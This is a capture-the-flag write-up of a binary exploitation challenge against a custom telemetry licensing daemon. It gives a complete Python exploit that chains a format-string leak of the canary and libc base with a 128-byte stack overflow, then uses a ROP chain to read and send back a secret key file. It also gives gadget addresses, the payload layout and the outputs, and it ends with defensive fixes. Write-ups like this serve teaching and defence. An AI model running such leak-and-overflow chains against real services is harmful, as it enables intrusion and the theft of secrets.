# Licence to Kill — format-string leak + 128-byte stack overflow → ret2libc read

| | |
|---|---|
| **Competition** | ADF CSA Cyber Skills Challenge 2026 (CSC) |
| **Mission** | The Grid Under Siege |
| **Category** | Binary Exploitation (BX) |
| **Difficulty** | Proficient · 210 pts |
| **Target** | `10.3.235.72:7911` — `HALCYON_TELEMETRY v2.3.1` licensing daemon |
| **Flag** | `FLAG{c79756b0935d068bd3dd1d83b5e88fdd40710960342f4da3aba4d9ed0170a44a}` |

**Print edition:** [`pdf/licence-to-kill.pdf`](../pdf/licence-to-kill.pdf)


## TL;DR

`telemetry-gateway-01` runs a custom licensing daemon speaking a four-command binary protocol. Two
flaws sit in the same session handler: `DeviceLabel` passes attacker text to `dprintf()` *as the
format string* (the `%n` filter is real but `%p`/`%s` reads leak anyway), and `LicenseReq` clamps a
16-bit length to `0x7ff` but then copies that many bytes into a **128-byte** stack buffer. The format
string leaks the stack canary and a libc return address; the overflow lands a ret2libc chain that
`open()`s `/opt/appliance/secrets/license.key`, `read()`s it, and `write()`s it back down the socket.
No PIE means every binary gadget is at a fixed address.

## The brief

> Halcyon Fieldworks sits in the Signal Grid — the telemetry, ground-station and field systems The
> Broadcaster uses to push its attacks across the country — and its licensing backbone is now one of
> those captured systems. One of its gateways, telemetry-gateway-01, runs a custom binary daemon
> speaking the Halcyon binary licensing protocol (HALCYON_TELEMETRY v2.3.1), and an internal audit
> flagged potential issues with how that daemon processes incoming requests. Retake the gateway and
> lift what it protects: recover the appliance license bootstrap secret stored at
> `/opt/appliance/secrets/license.key`.

**Flag format:** `FLAG{64_lowercase_hex_characters}` · **Skills:** format-string leak, stack overflow, canary bypass, ret2libc, ROP

## What we were looking at

| Item | Detail |
|---|---|
| Target | `10.3.235.72:7911` (TCP) |
| Service | `telemetry_daemon` — x86-64, stripped, no PIE (0x400000), 14,632 bytes |
| Supplied artefacts | `telemetry_daemon` + `libc.so.6` (Debian GLIBC 2.36-9+deb12u14) |
| Credentials | none — anonymous protocol access |

```text
$ checksec --file=telemetry_daemon
Arch: amd64-64-little | RELRO: Partial | Stack: Canary found | NX: enabled
PIE: No PIE (0x400000) | SHSTK: Enabled | IBT: Enabled
```

No PIE is the gift: every binary gadget and the global `.bss` buffer are at fixed addresses, so only
the canary and the libc base need leaking.

## Attack chain at a glance

```text
 [0] 1-byte command dispatch   0x01 DeviceLabel · 0x02 LicenseReq · 0x03 Status · 0x04 Close
      ▼
 [1] 0x01 → dprintf() with the client's label      format string (%n filtered, %p/%N$lx work)
      │  %24$lx = canary   ·   %42$lx = __libc_start_main+0x2724a → libc base
      ▼
 [2] 0x02 → memcpy up to 2047 bytes into a 128-byte stack buffer, 136 below the canary
      │  no PIE → binary gadgets (pop rdi / pop rsi; pop r15) + libc pop rdx
      ▼
 [3] Chain                      open("/opt/appliance/secrets/license.key")
      │                          → read(fd 3) → write(fd 4) → exit
      │  two quirks: the child CLOSES the listener so open() = fd 3; the handler returns only on
      │  recv() <= 0, so the client must SHUT_WR and keep reading
      └─▶ license.key
          FLAG{c79756b0935d068bd3dd1d83b5e88fdd40710960342f4da3aba4d9ed0170a44a}
```

## Reconnaissance

1. Grab the banner and command surface.

```bash
$ python3 -c "import socket;s=socket.create_connection(('10.3.235.72',7911));print(s.recv(4096))"
b'HALCYON_TELEMETRY v2.3.1\nProtocol: 0x0231\n
  Commands: 0x01=DeviceLabel 0x02=LicenseReq 0x03=Status 0x04=Close\nREADY\n'
```

**Read:** 1-byte command dispatch; `0x01` reads into `.bss`, `0x02` takes a 2-byte little-endian
length, `0x03` is a static banner, `0x04` closes.

2. Prove the format-string bug. The `DeviceLabel` path walks the string, honours `%N$`, rejects
`n`/`N`/`hn`/`hhn`, but reaches `dprintf(fd, bss_buf)` on the "no more `%`" path — so a lone `%p`
still fires:

```text
$ send 0x01 + "%p.%p.%p"
LABEL_ACK: (nil).(nil).0x7f0cafb070a0
```

3. Read the overflow in the disassembly (`x86_64-linux-gnu-objdump`, since the arm64 host's default
`objdump` refuses x86). The session handler lives at `0x401316`–`0x4015ea`; its frame is `buf[128]` at
`rsp+0x10`, canary at `rsp+0x98`, six saved registers, return at `rsp+0xd8`. The copy is
`mov edx,0x7ff; cmp ax,dx; cmova eax,edx` (clamp to 2047) then `lea rdi,[rsp+0x10]` + `rep movsq` —
2047 bytes into 128.

## The investigation

### Hypothesis 1 — the `%n` filter is the bug to defeat

The filter looked like the intended vulnerability, but it is genuinely effective for *writes*. What it
does not do is stop reads (`%p`, `%s`, `%N$lx`). That reframed the format bug as a **leak primitive** —
exactly what the overflow needs: a canary and a libc base.

### Hypothesis 2 — a combined positional format probes the frame

`%1$lx.%2$lx…%40$lx` came back with the `%` characters stripped. The fix was to probe **one specifier
per command** on a single connection (the same `fork()`ed child keeps the same canary and base):

```text
pos 24 -> 0x80af94e44c099b00   stack canary (low byte 0x00)
pos 32 -> 0x40173b             return address into main (no PIE, expected)
pos 42 -> 0x7f0caf95e24a       libc: __libc_start_main + 0x2724a
```

The last one pins the base offline: `__libc_start_main` is at `0x27280` and `call rax` (main) at
`0x27248`, so the return address is `0x2724a`; `0x7f0caf95e24a - 0x2724a = 0x7f0caf937000`, page-aligned.

### Hypothesis 3 — the overflow fires on send

It does not. After the oversized copy the handler *loops back to `recv()`*; the corrupted return
address is only consumed when `recv()` returns ≤ 0 — i.e. when the client half-closes. The exploit must
`shutdown(SHUT_WR)` after the payload or the chain never runs.

## What didn't work

| Attempt | Result | What it ruled out |
|---|---|---|
| Combined `%1$lx.%2$lx…` positional probe | `%` characters stripped from the reply | probe one specifier per command |
| `read(5, …)` in the chain | `openat(...) = 3`, `read(5) = EBADF` | child closes the listening socket — fd 3 is free |
| Send the overflow payload and wait | no output; `strace` showed writes after the client left | the handler loops to `recv()`, doesn't return |
| Treat `DeviceLabel` as a write primitive | `%n` genuinely blocked by the filter | it is a leak primitive; the overflow supplies the write |

The pattern: the two bugs are complementary, not interchangeable — one leaks, the other writes, and
neither works until the connection lifecycle (the missing half-close) is understood.

## The breakthrough

The decisive observation was that the handler never *returns* after the echo — it jumps back to
`recv()`. The corrupted return address is dead until `recv()` sees EOF. A half-close (`SHUT_WR`) makes
the daemon see EOF, unwind into the chain, and push the key back down the *same* socket (the read
direction stays open so the ROP `write()` has somewhere to go). This one line of protocol behaviour —
not an offset or a gadget — was what turned a "works but returns nothing" exploit into a working one.

## Exploitation

### 1. Leaks

```python
def leak(spec):
    s.sendall(b'\x01' + spec.encode())
    t = rx(s, stop=b'\n').decode('latin1').replace('LABEL_ACK: ', '').strip()
    return int(t, 16) if t and t != '(nil)' else 0

canary, ret = leak('%24$lx'), leak('%42$lx')
libc = ret - 0x2724a
```

### 2. ROP chain — `open`/`read`/`write` into the daemon's own `.bss`

The path string and scratch buffer live in `.bss:0x4040e0` (the very buffer that received our
payload). File descriptors are deterministic: the child closes the listening socket (`fd 3`) before
the handler, so `open()` gets fd 3 and the connection is fd 4.

| gadget | address |
|---|---|
| `pop rdi ; ret` | `0x4014b0` (binary) |
| `pop rsi ; pop r15 ; ret` | `0x4014ae` (binary) |
| `ret` (alignment) | `0x40101a` (binary) |
| `pop rdx ; ret` | `libc+0xfdf0d` |
| `open` / `read` / `write` / `exit` | `libc+0xf7fc0` / `+0xf82a0` / `+0xf8340` / `+0x3e680` |

Payload layout (offset from the copy destination):

```text
0x00  136 bytes filler
0x88  canary
0x90  rbx, rbp, r12, r13, r14, r15   (48 bytes)
0xc0  ROP chain
0x300 "/opt/appliance/secrets/license.key\0"
0x380 scratch (read destination)
```

Function-entry alignment matters for glibc's SSE paths: with `rsp % 16 == 0` at the chain start, a
function address must land on an **even** qword index; insert a `ret` sled slot whenever the parity is
wrong.

### 3. Full exploit

```python
import socket, sys

HOST = sys.argv[1]; PORT = 7911
OFF_RET     = 0x2724a     # __libc_start_main + 0x2724a (return from `call rax` = main)
POP_RDI     = 0x4014b0
POP_RSI_R15 = 0x4014ae
RET         = 0x40101a
LIBC_POP_RDX = 0xfdf0d
LIBC_OPEN, LIBC_READ, LIBC_WRITE, LIBC_EXIT = 0xf7fc0, 0xf82a0, 0xf8340, 0x3e680
BUF, PATH_OFF, DEST_OFF = 0x4040e0, 0x300, 0x380
KEY = b'/opt/appliance/secrets/license.key\x00'

def rx(s, stop=None, t=0.5):
    s.settimeout(t); out = b''
    try:
        while True:
            d = s.recv(8192)
            if not d: break
            out += d
            if stop and stop in out: break
    except Exception: pass
    return out

s = socket.create_connection((HOST, PORT), 8); rx(s, t=1.0)

def leak(spec):
    s.sendall(b'\x01' + spec.encode())
    t = rx(s, stop=b'\n').decode('latin1').replace('LABEL_ACK: ', '').strip()
    return int(t, 16) if t and t != '(nil)' else 0

canary, ret = leak('%24$lx'), leak('%42$lx')
libc = ret - OFF_RET

chain = [RET]
def align():
    if len(chain) % 2: chain.append(RET)
def call(fn, rdi=None, rsi=None, rdx=None):
    if rdi is not None: chain.extend([POP_RDI, rdi])
    if rsi is not None: chain.extend([POP_RSI_R15, rsi, 0])
    if rdx is not None: chain.extend([libc + LIBC_POP_RDX, rdx])
    align(); chain.append(libc + fn)

call(LIBC_OPEN,  rdi=BUF + PATH_OFF, rsi=0, rdx=0)      # fd = 3 (child closed the listener)
call(LIBC_READ,  rdi=3, rsi=BUF + DEST_OFF, rdx=0x100)
call(LIBC_WRITE, rdi=4, rsi=BUF + DEST_OFF, rdx=0x100)
call(LIBC_EXIT,  rdi=0)

p  = b'A' * 0x88 + canary.to_bytes(8, 'little') + b'B' * 48
p += b''.join(x.to_bytes(8, 'little') for x in chain)
p  = p.ljust(PATH_OFF, b'C') + KEY
p  = p.ljust(DEST_OFF, b'D')

s.sendall(b'\x02' + len(p).to_bytes(2, 'little') + p)   # little-endian length!
s.shutdown(socket.SHUT_WR)                              # EOF -> handler returns -> ROP runs
print(rx(s, stop=b'FLAG', t=2.5).decode('latin1'))
```

### 4. Result

```text
[+] canary  = 0x80af94e44c099b00
[+] retaddr = 0x7f0caf95e24a
[+] libc    = 0x7f0caf937000
[+] payload = 896 bytes
LICENSE_ACK: License validated for device 'AAAA...'
c79756b0935d068bd3dd1d83b5e88fdd40710960342f4da3aba4d9ed0170a44a
```

## Capturing the flag

```text
FLAG{c79756b0935d068bd3dd1d83b5e88fdd40710960342f4da3aba4d9ed0170a44a}
```

The flag body is exactly 64 lowercase hex characters, matching `FLAG{64_lowercase_hex_characters}`.
Verified twice: against `127.0.0.1:7911` (a qemu replica with a fake key) and against the live target —
both return the file contents followed by NUL padding from the 256-byte `write`, confirming the read
length and the fd arithmetic.

## How we solved it — reasoning

- **Prior art first.** A near-identical ADF CSA 2026 daemon challenge (Dead Reckoning) set the method —
  disassemble the frame codec off the `shl/or` assembly, then find the sink — but the vulnerable class
  had to be re-derived here, because this daemon has no auth gate; the dangerous sinks are simply
  reachable.
- **Two bugs, one a leak, one a write.** The `%n` filter is effective for writes but not reads; a lone
  `%p` reaches `dprintf` after the walk skips it. That made `DeviceLabel` a leak primitive, which is
  exactly what the `LicenseReq` overflow needed.
- **Correlating the clamp with the buffer size.** `cmp ax,0x7ff / cmova` looks sane until you measure
  the destination: 136 bytes of headroom, 2047 bytes of copy. The clamp *is* the bug.
- **Identifying the libc leak instead of guessing.** Disassembling the supplied libc located
  `__libc_start_main`'s `call rax` at `0x27248`; the `+2` return address `0x2724a` matched the leaked
  low nibbles, giving an unambiguous base.
- **The local replica as ground truth.** On arm64, the daemon ran under `qemu-x86_64` with the exact
  Debian 12 libc and a fake key; `-strace` answered which fd `open` returns, whether the payload
  arrives in one `recv`, and where the chain crashes — questions the remote target couldn't answer.
- **The three dead ends (and what each taught).** A combined positional format came back with `%`
  characters stripped, so we probed one specifier per command on one connection. A first chain used
  `read(5)` on the assumption that fds 0–4 were all busy; `strace` showed `openat(...) = 3` and
  `read(5) = EBADF` — the child closes the listening socket, so fd 3 is deterministic. And the exploit
  "worked but returned nothing" until we realised the handler loops back to `recv()` and only consumes
  the corrupted return address at EOF, i.e. on a half-close.
- **Verification.** The identical script ran against `127.0.0.1:7911` (qemu replica, fake key) and
  against the live target; both returned the file contents followed by NUL padding from the 256-byte
  `write`, and the flag body is exactly 64 lowercase hex characters.

## Traps and gotchas

- **Length prefix is little-endian** (`or eax, edx` after `shl edx,8`), not big-endian like some
  sibling daemons in this event.
- **The overflow does not fire on send** — `recv() <= 0` is the trigger; half-close (`SHUT_WR`) and keep
  the read direction open.
- **`open()` returns fd 3, not 5** — the child closes the listening socket before the handler.
- **One specifier per `DeviceLabel` command** — the filter mangles long positional formats; successive
  single-`%N$lx` commands share the same canary/base (one `fork()`ed parent).
- **Alignment** — `movaps` faults if a function is entered with `rsp % 16 == 0`; insert a `ret` slot so
  every call lands on an even chain index.
- **The `%n` filter is genuinely effective** — don't waste time turning `DeviceLabel` into a write
  primitive.
- **`checksec` reports `SHSTK: Enabled` / `IBT: Enabled`, yet the chain returned normally.** The
  engagement notes do not record why CET was not enforced at runtime (the binary likely was not
  actually compiled/run with shadow-stack protection), so flag this as unexplained rather than
  assuming a shadow-stack bypass.
- **The `LICENSE_ACK` echo precedes the ROP output.** In `0x02` the daemon echoes the device label
  before the vulnerable copy returns, so the key arrives *after* the ack line — don't misread the ack
  as a failed chain.

## Defending against this

- **Pass a literal format string** — `dprintf(fd, "%s", bss_buf)` — so attacker text can never reach
  the format position.
- **Clamp the `LicenseReq` length to the destination size** (128), not `0x7ff`; the overflow exists
  because the clamp and the buffer size were never reconciled.
- **Build with PIE and Full RELRO** — fixed addresses for every gadget and a writable GOT are what made
  the ret2libc chain trivial to assemble.
- **Use `recv` return handling that treats EOF before a complete frame as an error**, rather than
  falling through into a return path that consumes corrupted state.
- **Drop unnecessary privileges and keep the key off the box** — the secret only needs to exist at
  provisioning time, not sit readable at `/opt/appliance/secrets/license.key` for the daemon's lifetime.

## Appendix — protocol

| cmd | name | behaviour |
|---|---|---|
| `0x01` | DeviceLabel | `recv(fd, bss_buf, 0x7ff)`, NUL-terminate, format-check, `dprintf(fd, bss_buf)` |
| `0x02` | LicenseReq | 2-byte little-endian length (clamped `0x7ff`), read into `.bss:0x4040e0`, copy to 128-byte stack buffer |
| `0x03` | Status | static banner |
| `0x04` | Close | reply then return |

## Tags

`pwn`, `binary-exploitation`, `custom-protocol`, `format-string-leak`, `stack-buffer-overflow`, `canary-bypass`, `ret2libc`, `rop`

---

*Evidence provenance: this write-up reconstructs the engagement on the original CSC lab instance
(`10.3.235.72`), which expired at the end of the event; transcripts are the ones captured during the
solve. The challenge has since been re-published on the ADFCSA 2026 Write-Ups board.*
